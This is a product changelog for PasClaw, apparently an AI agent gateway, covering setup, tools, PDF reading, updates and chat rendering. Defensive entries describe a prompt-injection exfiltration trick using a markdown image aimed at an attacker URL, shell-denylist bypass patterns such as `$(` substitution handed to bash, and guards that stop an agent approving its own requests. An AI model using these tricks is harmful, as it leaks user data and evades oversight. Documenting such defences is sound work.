- **2026-12-15** — A marketing team, built in beside the executive team: `pasclaw team up marketing-team --goal "..."`. A Head of Marketing routes seven specialists: a Strategist (the audience, the position, the voice, as `positioning.md`, which every other role reads first), a Content Writer, a Social Media Manager (posts written per network, and the calendar), a Search and AI Visibility Lead, a Lifecycle Marketer (email sequences), a Creative Director (briefs, and images or video when a tool such as the Replicate MCP server is connected) and a Marketing Analyst (reads the exports you drop in `marketing/data/`). Search is one role for SEO and for AI answers, which go by AEO (answer engine optimization) and GEO (generative engine optimization): `search/ai-visibility.md` holds the questions buyers ask assistants, whether the brand is named and cited for each, why, and the fixes in order. Deliverables are files under `projects/<project>/marketing/`. Two rules are in every role: nothing is published from the team (accepted work is *ready*, listed in `summary.md` for you to post; anything going out or costing money is asked through Needs you), and no number is invented (it comes from a tool or a file, with its source, or is labelled an estimate; what an assistant answers is recorded from a tool, never recalled). Eight agents cost like the two or three the goal needs, as the executive team's nine do: a specialist with no mail and no open task is not woken. There is no built-in connection to X, LinkedIn, Instagram or an analytics source; publishing stays yours. A team name that is not a template is now answered with the names that are (`POST /v1/teams/up`), so "start a marketing team" asked of the desktop finds `marketing-team`. See [Teams → The marketing team](docs/teams.md#the-marketing-team). Covered by `make test-teams` (shape, slugs shared with no other built-in, the wording that is the behavior, and the wake economy against the real policy) and `make test-desktop-routes`. Run once end to end through the relay: the Head wrote the plan and tasks with `waits_on`, its verdict released them, and the two owners woke; that run found the Strategist's prompt telling it to wait for its own file, which is fixed.
- **2026-12-15** — Connect to PasClaw, in the FireMonkey desktop and Studio. Before this, a desktop pointed at the wrong port had no way to change it: its address came only from `PASCLAW_GATEWAY`. Now the desktop tries the address it saved, then the gateway this machine is running (from `run/gateway.json`, on whatever port it bound), then `127.0.0.1:8088`. For a gateway on this machine it uses the token from that machine's `config.json`. When nothing answers, or the token is refused, a **Connect to PasClaw** window asks for the address and the token. It tests them before saving (`desktop.ini` `[gateway]`) and then starts the desktop. The window is also in the Menu. Studio's default address was `127.0.0.1:8080`, which no gateway listens on unless told to, so a fresh Studio could not find a fresh gateway. The default is now `8088`, and a saved old default is moved to it once. When Studio cannot connect, it shows the same card (Server URL and Bearer token, tested, then written to Settings › Gateway connection), and the header's **Connect** button opens it while offline. The web UI and the web desktop are served by the gateway itself, so they cannot be on the wrong port. See [desktop/README.md → Finding the gateway](desktop/README.md#finding-the-gateway).
- **2026-12-13** — Tool failures seen in the Docker image, each fixed at its cause (found in a live container's transcript, where reading one PDF took 16 tool calls). **The knowledge base could not be searched until a restart:** `kb_search` / `kb_get` were registered once at start, and only when `kb.db` already had a source, so a document added in the KB tab of a running gateway (a fresh container has none) had no search tool; asked about it, the model went looking with `tool_search` and called `db_tables`. They are now a live source, listed on the next request once the knowledge base has a source (gone again when it has none); a `kb.db` that stops opening keeps them, so a call still reports the driver's reason. **PDFs lost most of their text:** the PDF reader decided whether a font had a `/ToUnicode` map by reading 800 characters from the font object's start, past its `endobj`, so Word's body font (`/F1`, WinAnsi) took the map of the Type0 font right after it and its text decoded to nothing; a 17-page Word staff report kept 33% of its words (against `pdftotext`), now 99%. **`db_*` tools without a database:** they were registered, deferred, even with no `database` section, so `tool_search` offered them and every call failed with "no database configured"; now they are registered only when a connection is configured (each entry point installs the section before it builds its registry, as `pasclaw mcp` already did). **Scripts for interpreters that are not there:** the image has bash and Debian's `perl-base` and no Python, but nothing told the model, and `execute_code`'s own description and its refusal of a Python script named `python3`. The system prompt now has a **This machine** line ("Interpreters installed here: perl. Not installed: python3, node, ruby, php"), probed from PATH once per process, and `execute_code`'s example and refusal name only an interpreter that is installed. **`execute_code` started outside the workspace:** only with the workspace restriction on did it start in the workspace; otherwise it inherited the gateway's directory (`/home/pasclaw` in the image), so a script could not open the `kb.db` that `shell_exec` had just listed. It now starts where `shell_exec` and the file tools do. Checked in a `debian:bookworm-slim` image with the runtime image's packages, against a fake model server that records each request: before, the prompt listed `db_tables` and the chat after a KB upload still had no `kb_search`; after, no `db_*` tool anywhere and `kb_search` on the next chat, with the machine line and a `perl` example. Covered by `make test-db-tools` (no database: no `db_*` tools), `make test-memory-search-roundtrip` (a knowledge base made after the registry: `kb_search` appears and finds the document, and goes when `kb.db` does), `make test-kb-pdf` (a WinAnsi font followed by a Type0 font keeps its text) and `make test-execute-code` (the interpreter line; the script starts in the workspace with the restriction off). Each fails with the change reverted. **Follow-ups:** Word writes each run of a line in its own text block at an absolute position ("November 2", "4", ",", " 2026"), and each became a line of its own, so "November 24" was never in the indexed text. The PDF reader now tracks where text sits (`Tm`, `Td`, `T*`, `TJ` adjustments and each font's glyph widths from `/Widths` or a CID font's `/W`) and joins a block to the line before it when it continues the same baseline, with a space only when there is a gap (no join across a new baseline or a `cm`); the staff report now matches 99.9% of `pdftotext`'s words, its lines read the same, and `make test-kb-pdf` pins the rule (fails reverted). `read_file` on a `.pdf` now returns its text through the same reader (it returned the file's bytes), so the model needs no `pdftotext`; a scanned PDF gets a plain error. `make test-read-file-encoding` covers it. The Docker image now carries `python3` and the `sqlite3` command (about 50 MB, measured), for the scripts a model writes; no poppler, since PasClaw reads PDFs itself. **Second review round:** the shell denylist no longer reads the body of a quoted here-document fed to a script interpreter (`python3 - <<'EOF'`, and `node`, `perl`, `ruby`, `php`, `lua`, `Rscript`): it is that language's program, and Perl's `eval { }` / `${name}` and Python's `del` were refused as shell (twice in the live transcript). The line that starts it, what follows its terminator, unquoted here-documents, ones fed to a shell or `cat`/`tee`, and unterminated ones are still read, and with the workspace restriction on its rules still read the body; `make test-shell-denylist-bypass` pins both halves (six cases fail reverted). And the interpreter line follows the shell backend (Codex review): under `shell_backend: docker` commands run in its container, whose PATH the host's says nothing about, so it says that and to check with `command -v` instead of listing the host's; `make test-execute-code` covers it with a Docker backend stand-in (fails reverted).
- **2026-12-12** — The setup wizard's optional second model is picked from a list, as the main one is. It was a text box even with Gemini picked for both, and the main model's list right above it. Now the same provider's list is offered, with a smaller tier of the family picked first (`gemini-3.5-flash-lite` beside a Flash or Pro, `-haiku-` beside Opus, `-mini` beside a GPT), a different provider's when it is set up already, and **Another model…** to type one; a provider whose key is typed on that step still has its id typed, prefilled with its default. Covered by `make test-webui-onboard-e2e` (a list, a smaller tier picked, Another model… and back, the saved router and fallback, and the pick for Gemini, Anthropic and OpenAI lists). Studio's **Providers** form does the same: its model and second-model fields are dropdowns of the provider's own models (`GET /v1/providers/<name>/models`) once the provider is saved, typed until then and listed after **Save Provider**; with the same provider for both, the second takes the main one's list with a smaller tier picked. A tier is now matched as a word in both, so `gemini` and `MiniMax` are not a `mini`. The pick is `GuessSmallModel` in `studio/PasclawText.pas`, covered by `make test-studio-text`; built for Windows and checked under Wine against a gateway with a fake OpenAI list (`gpt-5` main, `gpt-5-mini` picked over `MiniMax-M2`). The combo edit style gained the edit's prompt, so an empty model field shows *model* again.
- **2026-12-12** — The `project` tool's `app` action also takes the entry sent with no extension at all: `"index"` for `index.html` (`"main"` for a python app's `main.py`), when the entry itself is not sent too, the answer's `note` saying so. The same Gemini that sent `index_html` sent this once that was put right, on the same app, and was refused with "the entry "index.html" is not in the app folder" again and again. Covered by `make test-project-app`.
- **2026-12-12** — Update PasClaw from the web UI. Settings shows a banner when a newer release is out -- it asks once, when Settings is first opened, and **Check for updates** in its sidebar asks again -- with **What's new** and **Update now**, which installs the release on the PasClaw machine the way `pasclaw update` does (the platform's asset, its sha256 checked). On Linux **Restart now** starts the new binary in the same process -- every inherited descriptor closed on exec so the ports are free, the same pid, so a supervisor sees no exit -- and the page reloads once the gateway answers; on Windows the installer opens on that machine. A PasClaw in a container is updated by its image, so there the banner says how (`docker pull fmxexpress/pasclaw` and recreate it; on a hosted server, relaunch it) and offers no button, and `pasclaw update` refuses too: detected by `/.dockerenv`, `/run/.containerenv`, or a root filesystem that is an overlay of docker, containerd or podman layers; `PASCLAW_IN_CONTAINER` overrides it. New routes `GET`/`POST /v1/update` and `POST /v1/update/restart`; the install itself moved out of the CLI into `ApplyUpdate`, which both use. See [Commands → update](docs/commands.md#update). Covered by `make test-update-gateway-e2e` (a real gateway and a fake GitHub API: the check, the install byte for byte, the restart running the new binary in the same process, a restart refused with nothing installed, a container refused), `make test-webui-update-e2e` (the same through Chromium: the banner by itself, Update now, Restart now and the reload, the container banner, Check for updates when up to date) and `make test-updater-versions` (container detection from a hosted gateway's real mountinfo, Docker's, podman's, a plain disk, a live CD's overlay, a host that runs Docker).
- **2026-12-12** — Two flaky failures of the web UI's setup-wizard test, fixed where they came from. "Unexpected end of JSON input": every writer of `config.json` truncated it and then wrote it, so a reader in between -- the test, a CLI command, the gateway's own read of the saved file -- could get an empty or partial file, and a crash mid-write would leave one. `config.json` is now written beside itself and renamed over (`WriteFileTextAtomic`), keeping its mode and writing through a symbolic link; `make test-atomic-write` reads it 2000 times while a writer replaces it and sees no torn read, where the old write gave 1960. On Unix the temp file is made 0600 for a file that is there and only given the file's mode once written, so a 0600 `config.json` is never readable by others while it is saved; the test watches the temp files of a 0600 file during saves and sees none readable by others, where chmodding after the write left 929 of 993 readable. "timed out waiting for the note": at page start the web UI drew the newest chat, which clears the transcript, alongside the check that writes "No provider can be used yet", so when that check answered first the note was wiped; it now runs after the chat is drawn. The test holds the chat list back so that order happens every time, and main's web UI fails it.
- **2026-12-12** — Three things that stopped an app from being built on a hosted gateway with `gemini-3.5-flash`, found in that gateway's transcripts. **The `project` tool's `app` action** was refused nine times in one chat: Gemini sent the page as `"index_html"` (the `.` of the key rewritten, a stray `"index": 1` beside it), so the entry was "not in the app folder", and then dropped `name` on every retry in the project's own `desktop-<project>` chat. `files` is now a list of `{"path", "content"}` in the schema and the app rules, so no model has a free-form key to mangle; the object form is still taken, a key like `index_html` (no `.`, a known extension after the last `_`) is written as `index.html` with a `note` saying so, and the stray non-text twin is dropped. A missing `name` falls back to the conversation's project (`desktop-<project>`, or one this process linked), and `project` is taken for it. A missing entry now lists the paths the call did send. **`execute_code`** runs bash or PowerShell, and Gemini sent it Python (`import json`, an HTML page in a string): the shell denylist answered first, `forbidden token "del"` and then `forbidden pattern "${"`, both from inside the HTML. A script that is plainly Python or JavaScript is now refused before the denylist with what to use instead. **The App pane** said "This gateway needs its token, which an app frame cannot send. Start it with --apps-port": a frame cannot send the bearer, and a gateway behind one proxied port has no second port to give. On the main port of a gateway with a token and no `--apps-port`, a `GET` of an app's file under its keyed URL, `/apps/<project>/~<key>/...` -- the key handed out only by `GET /v1/apps/<project>`, behind the token -- is now served without the bearer and with `Content-Security-Policy: sandbox allow-scripts allow-forms allow-pointer-lock`, so the page is an opaque origin wherever it is opened, and nothing else is: the plain path, a wrong key, another project's, a `POST`, a `..` and the API still want the token. Checked in Chromium: framed or in a tab of its own, the app renders and its modules run, `self.origin` is `null`, `localStorage` throws and the API is out of reach. The web UI and the FMX desktop already framed the keyed URL; Studio probed the plain one and now probes the keyed. See [Desktop → The frame key](docs/desktop.md#the-frame-key). Covered by `make test-project-app` (the list form, the key repair, the name from the conversation, the entry refusal's list), `make test-execute-code` (Python and JavaScript named, bash, ImageMagick's `import` and bash's `let` left alone) and the new `make test-app-frame-token-e2e` (the real gateway with a token; it fails against the previous gateway with a 401). Built for Windows with Delphi 13, gateway and Studio.
- **2026-12-12** — `pasclaw update` installs from the release again. It looked for assets named `pasclaw_<os>_<cpu>`, which no release has ever had, so it found nothing to install; and it read the download as text, which would have mangled any binary it did find. It now takes the asset made for its platform: on Windows the setup zip (`PasClaw-<ver>-x64-setup.zip`, the x64 one on Windows on ARM; `-x86-setup.zip` for a 32-bit build), unzipped and opened with the installer set to install into the folder this `pasclaw.exe` runs from, so an installed copy is upgraded in place and a portable one replaced where it is; on Linux the tarball, whose `pasclaw` replaces the running binary. The bytes are written as they arrive, and checked against the sha256 digest GitHub lists for each asset. The download goes into a new folder in the temp folder, made in one step with a random name and readable only by you (0700), so another user on the machine can't make it first and plant the `pasclaw` that gets installed. Releases ship the installers zipped only, no bare `-setup.exe`. `PASCLAW_UPDATE_API` points it at another API base. See [Commands → update](docs/commands.md#update). Covered by `make test-updater-versions` (which file each platform picks) and `make test-update-e2e` (a fake GitHub API: a copy of the binary replaced byte for byte from a tarball holding every byte value, a wrong digest and a failed download leaving it untouched, nothing left behind). SHA-256 itself was wrong in every Delphi for Linux build: its 32-bit words were `LongWord`, which is 64 bits wide there, so the rotations and sums never wrapped and no digest or LINE/WhatsApp webhook signature came out right; they are `UInt32` now, checked by the new `make test-sha256` (FIPS 180-4 and RFC 4231 vectors). Built for Windows and Linux with Delphi 13: the Delphi Linux build passes `test-update-e2e` (and failed its digest check before the `UInt32` fix), and under Wine the Windows build downloaded a setup zip, checked its sha256, and started the installer in it with `/DIR="C:\pc upd\bin"`, the folder it ran from; with a wrong digest it started nothing.
- **2026-12-12** — The agent can read and work the FireMonkey desktop's screen, by name. While a FireMonkey desktop is connected the gateway offers three tools. `ui_tree` lists every open window and the controls in it, one per line (role, name, position and size, a text box's value), then the desktop's icons and the taskbar. `ui_click` clicks a control by its name, and `ui_type` types into a text box or picks a choice in a drop-down list. A click or typing answers with the screen a moment later, so the model sees the dialog it opened. Each call is a round trip over the desktop's own event feed: the desktop subscribes with `?ui=1`, walks its FireMonkey controls when a `screen_request` names it, and posts the answer back. Reading asks nobody. A click or typing asks you first with the permission question the desktop shows in **Needs you**, unless you allowed it for the chat or set **Agent clicks and typing** in the Menu to allowed (off by default, saved in `desktop.ini`). It looks before it asks: a name that finds nothing, or several things, goes back to the agent without a question, and the question names the one control found (*click button "OK" in "New Project"*). The click then refuses to land on anything else. Your own answers can't be given through the screen, asked or not: a decision, a held tool call, or a verdict on a task, whether from Needs you or a task window's **Accept**. Neither can the switch be flipped that way, so no agent can approve its own request, accept its own work, or stop the asking. The browser desktop and Studio don't offer their screens. See [Desktop → The agent and your screen](docs/desktop.md#the-agent-and-your-screen-firemonkey-client). Covered by `make test-client-screen` (the list text and find-by-name) and `make test-screen-tools-e2e` (the real gateway, a scripted model and a fake desktop: offered only while a desktop offers its screen, the round trip, ask then deny and allow, the switch, the tools gone with the desktop). Built for Windows with Delphi 13 and run under Wine against the real gateway, where a scripted model opened the Menu, clicked **New Project...**, typed a name and clicked **OK**, and the project was made; with every question allowed, its **Yes** on a submitted task's **Accept** was refused and the task stayed in review.
- **2026-12-11** — The FireMonkey desktop no longer freezes while agents work, and long chats stay quick. Measured under Wine by timing how long the desktop's window takes to answer a message: with an agent adding a task every half second, the UI thread was blocked for 21.7 s of 25 s (the longest freeze 3.8 s); now 4.8 s, the longest 0.19 s, and the 2 s freeze after start is gone. Every event from the gateway re-read the board, and building the Projects tree then asked the gateway for each project's app, each project's tasks and each task's jobs, one call at a time on the UI thread, before throwing the tree and the desktop icons away and building them again. Now the board read fetches all of that off the UI thread with the project list; the tree is updated in place (rows already there keep their item and new tasks are added after them, so what you expanded or selected stays put), and neither the tree nor the icons are touched when nothing they show changed. The Menu, which called the gateway once per app each time it opened, uses the same read, and the end of a chat turn asks whether the turn left an app, and reads the version it pins, from a worker. A chat window also drew its whole conversation again two or three times a turn, so each turn stalled longer than the last (3.0 s at the first of four turns, 5.0 s at the fourth); it now adds only the new turns, about 0.8 s a turn however long the chat (most of it drawing a 15 KB reply), and streamed pieces are painted in batches, added to the reply instead of setting its whole text again for each one. Studio was measured the same way: no tab polls the gateway and its loads run off the UI thread, so a tab switch costs FireMonkey styling, laying out and drawing the page (with the GDI+ renderer Wine needs; Windows draws with Direct2D). FireMonkey styles a control the first time it draws it, so the first visit to a page styled every control on it and then drew the page again. Studio now styles the hidden pages in the background, about 15 ms at a time, from two seconds after it starts and after a theme change: the first visits to all fourteen tabs stall 4.2 s in all under Wine instead of 6.6 s, for about 0.6 s of short stalls in the first seconds after start (none over 0.25 s). The header tabs, drawn flat, still ran the style's hover and press colour fades, which showed nothing but repainted the window at every step; they are gone, and switching back to a page already seen stalls about a quarter less (0.96 s against 1.25 s over four switches). Opening the MCP tab's Tool page crashed Studio with an access violation: building a tool's form emptied the scroll box itself, its content layer and style, instead of the rows in it. The form now clears and fills the scroll box's content. New [tools/uiping](tools/uiping/uiping.dpr): `uiping "PasClaw Studio" 30` prints how long a window's UI thread takes to answer, to measure the same on Windows.
- **2026-12-10** — Setup in the FireMonkey desktop. Its Menu has **Set up PasClaw...**: the web UI's own wizard in a window (provider and key, model, profile, MCP servers, memory, safety), as the web desktop shows it, opening by itself on a gateway with no provider it can use where setup was never done by any client or `pasclaw onboard` (`TPasClawClient.Onboarding`, `GET /v1/onboarding`); finishing it records setup done by `fmx-desktop`, and closing it in the page or **Start chatting** closes the window (Start chatting opens Chat). A web view has no page around it to tell, so the wizard shown on its own at top level makes those a navigation to `/?setup=<client>&closed=close|chat`, which the window watches for and which says to close the window if nothing does. See [desktop/README.md](desktop/README.md). Covered by `make test-client-api` (the setup state of a fresh gateway and of one with a usable provider) and `make test-webui-onboard-e2e` (the wizard alone at top level: Escape and Start chatting navigate, Done records by the host's name); built for Windows with Delphi 13 and run under Wine against a fresh gateway, where the Setup window opened by itself.
- **2026-12-10** — Setup in Studio, the web UI's steps. Studio's onboarding card had two steps, the provider and memory; it now walks the web UI's setup: **Providers** (Studio's own form: provider, key, model and a second model; saving brings the card back), a **profile** in the card (the gateway's profiles, stock first and recommended, what the picked one sets, and config.json's own values for those cleared on request), **MCP servers** (the MCP tab with its directory), **Memory** (Memory › Setup), **Safety** in the card (where commands run, workspace restriction, edit checkpoints, usage counters, the heartbeat and its interval, each shown as in effect), then **Done**, listing what was saved and recording setup for every client. A step that sends you to a form leaves **Continue setup** in the header, which brings the card back at the next step. It opens by itself only when the gateway says setup was never done and no provider can be used (`GET /v1/onboarding`), so setup done in the CLI, the web UI or a desktop is not offered again in Studio, and a provider saved outside setup no longer pops the card. The words and the clash and in-effect logic are in `studio/PasclawText.pas`, covered by `make test-studio-text`; built for Windows with Delphi 13 and walked through under Wine against a fresh gateway (opened by itself; low-token picked with config.json's own `tool_output_cap` cleared; the MCP tab and back; the heartbeat on; recorded as done by `studio`).
- **2026-12-10** — Setup in the web desktop, and one record of setup for every client. The desktop (`/desktop`) has **Set up PasClaw...** in its menu: the web UI's own wizard in a window (provider and key, model, profile, MCP servers, memory, safety), opening by itself on a fresh gateway, **Start chatting** opening Ask. Setup is now recorded where every client reads it: finishing it in the web UI, the web desktop or `pasclaw onboard` writes `"onboarding": {"done_at", "by"}` to `config.json`, and new `GET /v1/onboarding` says whether setup was done and whether a provider can be used (`POST` records it), so a client opens setup by itself only on a gateway with neither, and setup done in one is not offered again in the others (a set-up gateway with no usable provider gets a note pointing at `/onboard`). `pasclaw onboard` also saves `config.json` as written now. It loaded the profile-merged, `${VAR}`-resolved config and saved that, so a key kept as a `${VAR}` reference to an environment variable was replaced in the file by the variable's value, and a re-run on a `config.json` that already named a profile wrote all of that profile's values back in as explicit settings, which then outlived a later profile switch. A key typed during onboarding is saved in `config.json` as before, and picking a profile there still applies and saves its values. The web UI and the web desktop also share their token, each using the other's when it has none. See [Gateway → Setup](docs/gateway.md#setup). Covered by `make test-webui-onboard-e2e` (the web desktop's Setup window end to end, recorded by `desktop`; a gateway set up by the CLI opening setup in neither web client) and `make test-onboard-cli` (`pasclaw onboard` answered with Enter: recorded by `cli`, the `${VAR}` kept, the profile's values left out); each fails with its part reverted.
- **2026-12-10** — Setup in the web UI, a step at a time. The first-boot dialog asked only for a provider, a key and a model, then memory; the rest of `pasclaw onboard` needed a terminal or the Settings page. Now the web UI's setup walks the same ground: **Provider** (a saved key kept when left empty; a local server's URL), **Model** from the provider's own list and an optional cheaper second model for simple turns and rate limits, **Profile** (**stock** first and marked Recommended — PasClaw's bench-grounded defaults, the same as no profile — the other profiles with what each sets, or **Customize each setting**, which adds a step for the loop-shaping and tool switches), **MCP servers** from the pasclaw.dev directory, **Memory** (search, reranking, facts, documents for the knowledge base), **Safety** (where commands run, workspace restriction, checkpoints, counters, the heartbeat), then what was saved and what waits for a restart. Each step saves as it goes; Back and Skip save nothing. It opens by itself when no provider is usable, and from `/onboard` and the new **Settings › Run setup**. New route `GET /v1/profiles` (each profile's layers, the running and the saved one). Fixed on the way: the memory setup route (the dialog's and the Memory tab's) saved `config.json` from the profile-merged, `${VAR}`-resolved config, so it wrote every `${VAR}` secret's value into the file in plain text and the profile's values in as the operator's own; it now saves the file as written, as `PUT /v1/config` does. `config.json` wins over a profile, and PasClaw wrote the whole `sandbox` and `auto_router` blocks into every file it saved, so the `security` profile's sandbox and `baseline`'s router switch never applied after a save; those fields are now written only when they differ from the default, like the rest. `/provider <name>` likewise saves the file as written. See [Gateway → Setup](docs/gateway.md#setup). Covered by `make test-webui-onboard-e2e` (every step against a real gateway, a fake model server and a fake directory; the memory save and a profile's sandbox each fail it reverted) and `make test-config-profile` (a profile's sandbox and router apply over a saved file; fails reverted).
- **2026-12-10** — The pasclaw.dev MCP directory in the web UI. The MCP tab has a **Directory** under the servers: the directory's servers, searchable, each with its transport, **View** (its page on pasclaw.dev) and **Add**, which opens the Add form filled from the server's own record (its URL or command, the variable its token is read from, its docs), or **Added** when it is configured; the Add form's **Start from the directory** lists the same servers. The gateway reads the directory once and keeps it 6 hours, in memory and on disk, so the page opens at once and offline; **Refresh** reads it again, and when it can't be read the last list is shown (or the bundled servers) and the page says so. A started server has **Refresh tools**: it connects again and lists its tools afresh instead of the 12-hour tools list the gateway keeps, for a server that changed its tools. New routes `GET /v1/mcp/directory`, `GET /v1/mcp/directory/<slug>` and `POST /v1/mcp/refresh`; a server PasClaw bundles keeps its tested sign-in (Replicate stays OAuth); `PASCLAW_MCP_HUB_URL` points the registry client elsewhere. See [MCP](docs/mcp.md). Covered by `make test-webui-mcp-e2e` against a fake directory (the list and its source line, search, View, kept across a reload and on disk, Refresh reading again, Add from the directory to a connected server marked Added, Refresh tools re-listing a ready server, the directory down; the cache and the refresh each fail the test reverted).
- **2026-12-10** — Studio's tool cards, for reading. An expanded card's args, result and error were the text as it came: an MCP result was JSON whose text was more JSON (Pulado's `list_games`, one line of backslashes), a script one JSON string with its lines run together as `\n`. Now each part reads the way the web UI's does: JSON as indented `key: value` lines, a list's items after a `- `, a short list of plain values on one line; JSON inside a string unwrapped in place and an MCP result down to what it holds (its text, an image, a link), keeping `isError`; a multi-line string as a block under its key, labelled with its language (`code (bash):`); text that is not JSON stays text, ANSI colours out; long strings cut at 4,000 characters and members past 100 counted. **Raw** shows the part as it came (the transcript stays where it was scrolled) and **Copy** copies that. The card's header names the call by its short arguments, `execute_code(lang=bash)`, `pulado__list_games(limit=10)`, instead of the arguments as they came. A result's pictures show under it as thumbnails, fetched once each in the background and kept small, opening full size in the browser on a click: an MCP image, a `data:image` string, or an http(s) URL with an image extension or under a key that names a picture (`cover`, `coverUrl`, `thumbnails`, `images[].url`); args never fetch one, since the model wrote them. The formatting is `ToolPartView` in `studio/PasclawText.pas`, covered by `make test-studio-text` (the Pulado shape, args without pictures, the script block and its label, plain text, errors, MCP images, links, lookalikes and `isError`, escapes and surrogate pairs, broken JSON, the limits, which URLs and keys are pictures; each fails with its part reverted). Built for Windows with Delphi 13 and checked under Wine against a real turn: a stand-in Pulado MCP server's `list_games` with both covers shown, an `execute_code` script as a block, Raw and back.
- **2026-12-10** — Tool cards are readable. A card's details were dumped as they came: an MCP result is JSON whose text is more JSON (`{"content":[{"type":"text","text":"{\"games\":[…"}]}`, a line of backslashes), a script in the arguments was one JSON string with its lines run together by `\n`, a list a screen-wide line. Now, in the web UI and the web desktop, each part is drawn for reading: JSON as a tree (objects and arrays fold, open two levels deep, long lists counted past 100), JSON inside a string unwrapped in place, an MCP result's envelope taken down to what it holds (its text, an image as a picture, `isError` kept); a multi-line string — `execute_code`'s script, `write_file`'s content, a shell's output — as a block with its line breaks, labelled with its `lang`; URLs as links, in a value or inside text; in a result (what a tool returned, not what the model wrote) an image's URL shows its picture, opening full size: a URL ending in an image's extension, in a value or in text, or one under a key that names a picture (`coverUrl`, `thumbnails[]`, `images[].url`; such a probe that does not load is taken away), at most 24 a part and loaded only when the card is open; a `data:image` is drawn wherever it is, arguments included, as it fetches nothing; text that is not JSON stays text, its URLs links, ANSI colours out. **Raw** shows a part exactly as it came, **Copy** copies that. One copy of the logic, `src/pkg/gateway/tool-view.js`, written into both pages by `scripts/gen-tool-view.py` (`make lint-tool-view` fails when a page's copy differs). See [Gateway → Chat](docs/gateway.md). Covered by `make test-tool-view` (both pages' copies: the Pulado shape unwrapped, a script as a block with its label, pictures from results only (by extension, by key, from text) and `data:image` anywhere, links in text with the text unchanged, at most 24 pictures a part, a picture that fails taken away, text left as text, everything escaped, MCP lookalikes left alone, long lists and strings cut, too-big text left as it came; it fails on main, and with the unwrapping, the links in text, the key hints, `data:image` or the cap reverted) and `make test-webui-chat-e2e` (a real card: the arguments a tree, Raw showing them as they came, Copy copying that).
- **2026-12-09** — Links, images and sources in chat replies. A URL the model wrote bare stayed plain text (a Pulado game link was not clickable), and an `&` in a link's or image's URL reached the browser as `&amp;amp;`, breaking it (a signed image URL, `…png?w=64&token=…`). Now, in the web UI's chat and the web desktop's: a bare URL and `<url>` are links, without the sentence's punctuation, quotes or trailing emphasis markers (`**https://x/app**` is a bold link to `/app`, as GFM ends an autolink); `&` is escaped once; a URL in a code span stays code, and a `*` in a URL is not emphasis. Images: one whose URL a tool in that turn returned shows inline (Pulado's generated art; the tool records say so, never a `⎿` line in the reply, which the model can write), as does one from the gateway, a `data:` image or a host you allowed; any other image the model wrote waits behind **Show** / **Always from <host>**, since loading it tells its server whatever the URL carries — the way a prompt injection gets what the model read out (`![](https://attacker/?q=…)`). A paragraph that is only an image URL is the image. Sources, as Perplexity shows them: `[1](url)` is a citation pill, numbered by first use, and a reply that cites ends with its sources as cards. The system prompt's rules say how to write all three (links as `[text](url)`, a tool's image on its own line as `![alt](url)` with its URL as given, a web page cited as `[1](url)`), so the model writes them on purpose rather than by habit. See [Gateway → Chat](docs/gateway.md). Covered by `make test-webui-markdown` (both pages: bare URLs, `&`, code spans, held and shown images, citations numbered by first use, a tool's JSON URL read with its escapes undone; each fails with its fix reverted, and main fails them all) and `make test-webui-chat-e2e` (a real turn: a tool's image shows and is fetched, another is held and not fetched until Show, a bare URL links, the pills and sources; the same after a reload, from the stored record).
- **2026-12-09** — Compaction follows a model's window when its provider's cached model list was saved before it knew it. The Context panel read "10k of 80k tokens · 13% of the compaction point" with Gemini 4 Neon, whose list gives 1,048,576 tokens: a provider's model list is cached for good, and one saved before lists recorded windows (2026-12-01), or before the model was released, gives it none, so compaction stayed at the 80K it uses for an unknown window instead of about 839K. Now the gateway fetches that provider's list again when it could give the model its window — no list cached, one saved before windows (lists now carry a `"windows"` mark), or one that does not name the model — once per provider per run: in the background when a turn starts (the turn does not wait; the loop reads the window every iteration), waiting up to 5 s when the Context panel counts, under the model picker's per-provider lock, and not when `context_window` is set (`RefreshModelsForWindow`). A list that names the model with no window is the provider's answer (OpenAI's lists never give one) and is not fetched again. And the panel no longer passes the 80K off as a window: with none known it reads "6.1k tokens · window unknown (?), compacts at 80k (7.6%)", the "?" opening why and what to set (`context_window`; the panel's Window box only redraws the bar); Studio's note says it in a line. See [Sessions → Compaction](docs/sessions.md#compaction). Covered by `make test-context-window-refresh-e2e` (a real gateway, a provider whose list gives windows: a cache from before windows is fetched again by the Context route and by a turn, once per provider; a marked list naming the model with no window is not, one without the model is; nothing with `context_window` set; each fails with its part reverted) and `make test-studio-text`. Against Gemini itself, with a cache from before windows and one from before Gemini 4, the panel now reports 1,048,576 tokens and compaction at 838,861.
- **2026-12-09** — A PowerShell `execute_code` script can use `$(...)`. Any script that built a string the usual PowerShell way, `"$($t.name)"`, was refused with `forbidden pattern "$(" (command substitution)`, because the shell denylist read PowerShell as bash. There `$(...)` builds command words and can reassemble a blocked command; in PowerShell it is the subexpression operator, its value never becomes a command name, and a plain `( )` (never refused) does the same. A PowerShell script is now checked without that one rule where PowerShell evaluates `$(...)` itself (code, double-quoted strings and here-strings); in single quotes, a single-quoted here-string or after `--%` it is text that reaches a shell it is handed to (`bash -c 'r$(printf m) x'`) and stays refused, as it does when the script cannot be read cleanly. Everything else stays (`iex`/`Invoke-Expression`, the blocked tokens, `${...}`, backtick escapes), and those refusals name the PowerShell way to write it (`[char]10` for a newline, `$env:NAME`) instead of bash advice. The tool's description now says what each shell refuses, so the model writes it right the first time. And `tool Pulado__list_games '{\"limit\":10}'`, quotes escaped for a command line the JSON no longer crosses (single quotes keep the backslashes, and the `tool` helper pipes it), is read without the backslashes instead of failing as invalid JSON. See [Tools → execute_code](docs/tools.md#execute_code). Covered by `make test-execute-code` (the refused script as the model wrote it, bash keeping the rule, `$(` in single quotes, a here-string, a nested subexpression or after `--%` still refused, scripts it cannot read cleanly keeping the rule, each refusal PowerShell keeps, and under `pwsh` when it is installed a `$(...)` script and a double-quoted `$(...)` handed to bash, which gets PowerShell's value) and `make test-tool-rpc` (escaped quotes as an argument and on standard input); each fails with its fix reverted. The same `execute_code` call, run through a gateway with `pwsh` and a fake code-mode Pulado server, now prints the catalog and the games where main refused it.
